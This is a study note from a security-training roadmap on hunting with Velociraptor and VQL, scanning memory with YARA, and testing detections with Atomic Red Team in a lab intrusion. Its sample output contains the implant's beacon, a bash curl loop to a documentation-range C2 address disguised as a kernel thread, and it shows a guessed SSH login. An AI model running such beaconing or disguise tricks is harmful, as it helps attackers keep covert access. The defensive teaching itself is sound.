---
title: "Velociraptor & Detection Testing"
parent: "[[S07 - Endpoint Detection & Threat Hunting]]"
order: 4
status: sub-node
difficulty: hard
aliases:
  - "Velociraptor"
  - "VQL"
  - "YARA"
  - "Atomic Red Team"
  - "detection testing"
tags: [security, velociraptor, vql, yara, atomic-red-team, purple-team]
category: Security Roadmap
verified: 2026-12-22
---

# Velociraptor & Detection Testing

**Parent:** [[S07 - Endpoint Detection & Threat Hunting]] | **Track:** [[Security Roadmap]]

> [!info] Sub-Node
> Finding one compromised server is half the job; the other half is the question that follows: "where else?". Velociraptor answers it by sending the same query to every machine at once and collecting evidence without logging in to each. The last part of the note turns the question around: instead of waiting for an attacker to test your detections, you run the attack yourself and check that every rule fires.

> [!abstract] What you will be able to do after this note
> - Explain how Velociraptor works and when to use it instead of the EDR console or osquery
> - Read and write VQL queries with `LET`, `foreach` and `chain`
> - Collect built-in artifacts and know the useful ones for Linux and Windows
> - Scan process memory and files with a YARA rule, and judge the false positives
> - Test detections by replaying attacks, with your own scripts and with Atomic Red Team

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **CompTIA CySA+ (CS0-003)** | 1.x Tools for analysis (YARA), 2.x incident response: scoping and evidence |
> | **Blue Team Level 2** | Threat hunting and digital forensics |
> | **GIAC GCIH** | Incident scoping, detection validation |

---

## 1. Why Velociraptor

> [!model] Mental model: a questionnaire sent to every machine
> Logging in to 400 servers one at a time to check one file takes days. Velociraptor is a questionnaire: you write the question once, every machine answers within minutes, and the answers come back in one table you can sort.

Velociraptor is an open-source endpoint tool for hunting, digital forensics and incident response (maintained by Rapid7 since 2021). A small agent runs on each machine and keeps a connection to a server. From the server's web interface, an analyst sends a **hunt** (one query to many machines) or collects from one machine.

| Tool | Best at |
| :--- | :--- |
| EDR console | Continuous recording, alerts, isolation; history of process and network events |
| osquery | Scheduled inventory and state queries in SQL; pairs with a fleet manager |
| Velociraptor | On-demand questions and evidence collection: files, memory, logs, forensic artefacts (registry hives, browser history, prefetch, the NTFS master file table) |

They overlap and companies often run two of them. Velociraptor is also popular with incident-response firms because the **offline collector**, a single program configured in advance, can be sent to a client who runs it, with no server or installation, and returns a ZIP of evidence.

The lab runs Velociraptor 0.77.6 on web01 without a server: `velociraptor query` runs VQL locally, and `velociraptor artifacts collect` runs a built-in artifact. `./vr.sh` wraps both.

**Practice:**
- [ ] Run `./vr.sh list | wc -l` and `./vr.sh list | grep -i ssh` to see how many Linux artifacts ship with it
- [ ] Explain when you would use Velociraptor rather than the EDR's live response shell

---

## 2. VQL: Queries Over Everything

> [!model] Mental model: SQL where the tables are functions
> In SQL you select from a table. In VQL you select from a plugin, a function that produces rows when called: `pslist()` gives processes, `glob()` gives files, `parse_journald()` gives journal entries. Plugins take arguments, and one query's rows can feed another's arguments.

The basics, from the lab's `vql/` files:

- `SELECT Pid, Name, Exe FROM pslist() WHERE Exe =~ "deleted"`: rows from a plugin, filtered with a regular expression (`=~`).
- `LET rule = '''...'''` stores a value or a query for later, like a variable.
- `foreach(row={...}, query={...})` runs the inner query once for each row of the outer one: for every journal file found by `glob`, parse it with `parse_journald`. This is how you turn "a list of things" into "something done to each".
- `chain(a=..., b=...)` joins the results of several queries into one table.

Things the lab taught the hard way:

- `Where` is a reserved word; a column called `Where` breaks the query (the YARA query names it `Found`).
- A query that searches for a string contains that string. The YARA hunt first matched its own query file in `/tmp` and the shell that ran it, so `vr.sh` copies the query to `/root` and the hunt skips processes whose command line mentions Velociraptor.
- Plugins differ by version; check `velociraptor query "SELECT * FROM info()"` and the plugin reference for the version you run.

**Practice:**
- [ ] Run `./vr.sh vql/hidden-processes.vql` and compare with `./hunt.sh 01` and `./hunt.sh 02`
- [ ] Write a VQL query that lists every file under `/etc/cron.d` with its modification and change times (`glob` returns `Mtime` and `Ctime`)

---

## 3. Artifacts

> [!model] Mental model: saved questions with instructions
> An artifact is a VQL query in a YAML file with a name, a description, parameters and notes on reading the result. Using one is asking a question someone already wrote carefully; writing one is how a team shares its best questions.

Useful built-in artifacts:

| Artifact | Answers |
| :--- | :--- |
| `Linux.Users.RootUsers` | Accounts with UID 0 |
| `Linux.Ssh.AuthorizedKeys` | Every authorised SSH key for every user |
| `Linux.Sys.Pslist` | Processes with details |
| `Windows.System.TaskScheduler` | Scheduled tasks and their actions |
| `Windows.Persistence.PermanentWMIEvents` | WMI filters, consumers and bindings |
| `Windows.KapeFiles.Targets` | A triage collection of forensic files (event logs, registry hives, prefetch and more) in one go |

A custom artifact is a YAML file with `name`, `description`, `parameters` and `sources` (the VQL). Teams keep their own in version control next to their detection rules, and the community shares artifacts through the Velociraptor artifact exchange. Velociraptor can also run **client event** artifacts continuously, which makes it a lightweight monitoring tool between hunts.

**Practice:**
- [ ] Run `./vr.sh Linux.Users.RootUsers` and `./vr.sh Linux.Ssh.AuthorizedKeys`; compare with hunts 05 and 06
- [ ] Turn `vql/hidden-processes.vql` into an artifact YAML with a parameter for the name pattern (you can keep it as a file; the lab has no server to upload it to)

---

## 4. YARA on Memory and Files

> [!model] Mental model: a wanted poster with fingerprints
> A hash identifies one exact file; change a byte and it no longer matches. A YARA rule describes features (strings, byte patterns, conditions), like a wanted poster that still matches when the suspect changes clothes.

A YARA rule has `meta`, `strings` and a `condition`. The lab's rule matches the C2 address in ASCII or UTF-16 (`wide`):

```text
rule lab_c2_address {
  meta: description = "C2 address seen in the web01 intrusion"
  strings: $ip = "203.0.113.50" ascii wide
  condition: $ip
}
```

`vql/yara-c2.vql` runs it over the memory of every process (`proc_yara`) and every file under `/tmp`, `/var/tmp` and `/etc` (`yara`). It finds the implant's memory and its file, and three security tools: the eBPF sensor, bpftrace and osqueryd, which hold the address because they recorded the beacon's connections. Security tools, log shippers and your own investigation are the classic false positives of memory scanning; exclude them by process path, never by name alone (an attacker can call a process `osqueryd`).

Where YARA rules come from: your own investigation (the strongest), threat-intelligence reports, and public collections. Write rules from features the attacker cannot change cheaply: a configuration structure or unusual code beats one string or one address. A single IP address would be better as a network block list; it is used here because it is the indicator the investigation produced.

**Practice:**
- [ ] Run `./vr.sh vql/yara-c2.vql` and explain each row
- [ ] Add a second string to the rule for the beacon path `/b` on port 8443, require both, and check which rows remain

---

## 5. Scoping and Collecting Evidence

> [!model] Mental model: from one patient to an outbreak
> One sick patient is a case; the same symptoms in five patients is an outbreak, and the response changes. Every indicator from the first machine (address, file hash, key, account name, process trick) becomes a question to every other machine.

After web01, scope with hunts across all servers:

- The C2 addresses in memory, files and the DNS and proxy logs (YARA, network logs).
- The attacker's SSH key in every `authorized_keys` (`Linux.Ssh.AuthorizedKeys`, search for the key, not the comment).
- Any UID 0 account other than root, any `/etc/ld.so.preload`, any program renamed like a kernel thread.
- Logins by alice, and by the same source address, everywhere.

Collecting evidence for later analysis or legal use:

- Collect before you change anything, and record what you ran and when (Velociraptor logs every collection it makes).
- Hash collected files; keep the originals unchanged and work on copies.
- Memory first, because it is lost at reboot; then volatile state (processes, connections); then disk.
- Mind the load: a YARA scan of all memory on a busy database server can slow it noticeably. Throttle hunts (Velociraptor has CPU and rate limits) and warn the owners.

**Practice:**
- [ ] List every indicator from the lab intrusion that you would hunt for across a fleet, and the Velociraptor or osquery query for each
- [ ] Collect `/var/log/edr/events.jsonl` and the implant from web01 with `docker cp`, and record their SHA-256 hashes in a small evidence log

---

## 6. Testing Detections

> [!model] Mental model: a fire drill
> You do not find out whether the smoke detectors work during a fire. You press the test button, on a schedule. A detection nobody has seen fire is a detection you hope works.

Three ways to test, from cheapest to most realistic:

1. **Replay recorded data**: S05's rule tests run Sigma rules over saved attack recordings in CI. Cheap and repeatable, but only as good as the recordings.
2. **Run small, single-technique tests**: **Atomic Red Team** (by Red Canary) is a library of tests, each a YAML file for one ATT&CK technique with the commands to run, prerequisites and clean-up. `Invoke-AtomicTest T1053.003 -ShowDetails` shows the cron tests, `-GetPrereqs` installs what they need, running it executes them, `-Cleanup` removes what they made. The PowerShell runner works on Linux with PowerShell 7. Run them only on lab or approved test machines.
3. **Emulate a whole intrusion**: chain techniques the way an attacker would, as the lab's `intrusion.sh` does, or with frameworks such as MITRE Caldera. Red and blue teams doing this together, rule by rule, is called **purple teaming**.

The lab's version: after `./up.sh && ./intrusion.sh`, `python3 detect.py` prints `17 alerts (72 matching events) from 12 of 12 rules; silent: none`. A rule listed under "silent" either has nothing to catch in this attack, or is broken. Both are worth knowing.

What to check in a test:

- Did the rule fire? With the right severity, technique and fields?
- Did it fire once, or 45 times for one beacon (alert fatigue)? `detect.py` groups repeats with `(x45)`; a real pipeline should too.
- Did it fire on the clean baseline (false positives)?
- How long from action to alert? Minutes matter for ransomware.

**Practice:**
- [ ] Break one rule on purpose (change a field name), re-run `detect.py` and confirm it appears under "silent"
- [ ] Read the Atomic Red Team test file for T1098.004 (SSH authorized keys) on GitHub and check whether `edr-lnx-103` would catch each test

---

## 7. What You Will Stumble Upon at Work

- **Velociraptor in incident-response retainers and MDR services**: the responder asks you to deploy its agent or run an offline collector. Knowing what it collects makes you a useful contact.
- **YARA in many places**: EDR consoles, email gateways, malware sandboxes, VirusTotal searches. The rule language is the same.
- **"Assume breach" exercises and purple-team days**: the detection engineers run Atomic tests and the SOC checks what it saw.
- **Breach and attack simulation (BAS) products** that run tests automatically every week and report coverage. Useful, but they test what the vendor wrote, not your specific environment.
- **Testing in production**: always with a change ticket and the SOC informed, or you will trigger a real incident response (or worse, teach the SOC to ignore it).

---

## Read the Output

Real output from the lab. Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] `./vr.sh vql/hidden-processes.vql`
> ```text
> Pid,Ppid,Name,Exe,CommandLine
> 305,1,bash,/usr/bin/bash," [kworker/u8:3-events] -c while :; do curl -s -m 3 -o /dev/null http://203.0.113.50:8443/b; sleep 20; done"
> 325,1,.x,/tmp/.ICE-unix/.x (deleted)," [kworker/0:1H] 86400"
> ```
> > [!note]- What it means
> > The same two processes osquery hunts 01 and 02 found, through a different tool. Velociraptor reads the program path the kernel reports for each process, which ends in "(deleted)" when the file is gone: PID 325's program was removed after it started. Both claim to be kernel threads. Both have PID 1 as parent, for different reasons: systemd started PID 305 as the attacker's service, while PID 325 was started in the background with `setsid nohup` and its parent shell exited, so it was adopted by PID 1.

> [!output] `./vr.sh vql/yara-c2.vql`
> ```text
> Found,Pid,Name,Detail,Rule
> memory,81,python3,python3 /usr/local/sbin/edr-sensor,lab_c2_address
> memory,106,bpftrace,bpftrace -q /usr/local/lib/edr/sensor.bt 4026532305,lab_c2_address
> memory,109,osqueryd,/opt/osquery/bin/osqueryd,lab_c2_address
> memory,305,bash," [kworker/u8:3-events] -c while :; do curl -s -m 3 -o /dev/null http://203.0.113.50:8443/b; sleep 20; done",lab_c2_address
> file,0,,/var/tmp/.font-unix/kworkerd,lab_c2_address
> ```
> > [!note]- What it means
> > The address is in the memory of five processes and one file. The sensor, bpftrace and osqueryd hold it because they recorded the beacon: false positives from security tools. PID 305 is the implant, and `kworkerd` is its script on disk. No other file under `/tmp`, `/var/tmp` or `/etc` contains it. Across a fleet you would exclude the security tools by path and look for any machine with a match left.

> [!output] `./vr.sh vql/ssh-logins.vql`
> ```text
> Time,Message
> 2026-12-22T23:38:50.188767Z,Failed password for alice from 172.23.0.3 port 47016 ssh2
> 2026-12-22T23:38:53.180563Z,Failed password for alice from 172.23.0.3 port 47032 ssh2
> 2026-12-22T23:38:55.024806Z,Failed password for alice from 172.23.0.3 port 47048 ssh2
> 2026-12-22T23:38:58.344115Z,Failed password for alice from 172.23.0.3 port 39330 ssh2
> 2026-12-22T23:38:58.817132Z,Accepted password for alice from 172.23.0.3 port 39342 ssh2
> ```
> > [!note]- What it means
> > Four wrong passwords for alice from one address within eight seconds, then a correct one from the same address: password guessing that succeeded. Each attempt uses a new source port, so each is a new connection. The success at 23:38:58.817 is the start of the intrusion; everything in the sensor log after it from alice's session belongs to the attacker. Next: search every server's logs for 172.23.0.3.

> [!output] `python3 detect.py --since 23:38:00` (last line)
> ```text
> 17 alerts (72 matching events) from 12 of 12 rules; silent: none
> ```
> > [!note]- What it means
> > Every rule fired at least once during the replayed attack, so none is broken for this attack. The 72 matching events collapse to 17 alerts because repeats of the same rule on the same thing are grouped (45 connections from the beacon are one alert). "Silent: none" says nothing about techniques that no rule covers: the reconnaissance commands and alice's password guessing raised no alert at all.

---

## Self-Check Questions

> [!question]- 1. What does Velociraptor do that an EDR console does not do as well?
> Ask an arbitrary question of every machine on demand and collect forensic evidence (files, memory, artefacts) at scale, including offline.

> [!question]- 2. What is a VQL plugin?
> A function that produces rows, such as `pslist()` or `glob()`, used in `FROM` like a table.

> [!question]- 3. What does `foreach` do in VQL?
> Runs an inner query once for each row of an outer query.

> [!question]- 4. Why did the YARA hunt first match itself?
> The query contains the string it searches for, so the query file and the process running it matched.

> [!question]- 5. What is a Velociraptor artifact?
> A named VQL query in YAML with description and parameters, shared and reused.

> [!question]- 6. Why is a YARA rule more robust than a file hash?
> It matches features that survive small changes to the file; a hash matches only one exact file.

> [!question]- 7. Why do security tools match memory scans for indicators?
> They hold the indicator themselves, because they recorded or are searching for it.

> [!question]- 8. In what order do you collect evidence?
> Memory, then volatile state (processes, connections), then disk; record what you ran and hash what you collected.

> [!question]- 9. What is Atomic Red Team?
> A library of small tests, one per ATT&CK technique, with prerequisites and clean-up, for checking that detections fire.

> [!question]- 10. What does a rule that stays silent during an attack replay tell you?
> Either the attack has nothing for it to catch, or the rule is broken; both need checking.

---

## Quick Cheat Sheet

| Goal | Command or fact |
| :--- | :--- |
| Run a VQL file | `./vr.sh vql/FILE.vql` |
| Run an artifact | `./vr.sh Linux.Users.RootUsers` |
| List artifacts | `./vr.sh list` |
| Local VQL by hand | `velociraptor query "SELECT * FROM pslist() LIMIT 5"` |
| YARA in VQL | `proc_yara(pid=..., rules=...)`, `yara(files=..., rules=...)` |
| Replay and test | `./up.sh && ./intrusion.sh && python3 detect.py` |
| Atomic Red Team | `Invoke-AtomicTest T1053.003 -ShowDetails`, `-GetPrereqs`, then run, then `-Cleanup` |

---

## Connections

- **Parent:** [[S07 - Endpoint Detection & Threat Hunting]]
- **Previous:** [[Threat Hunting Method & Living off the Land]]
- **Related:** [[Detection-as-Code & Tuning]], [[Sigma Detection Rules]], [[Hunting C2, Tunnelling & Exfiltration]], [[S10 - Incident Response & Forensics]], [[S12 - AI in the Blue Team]]
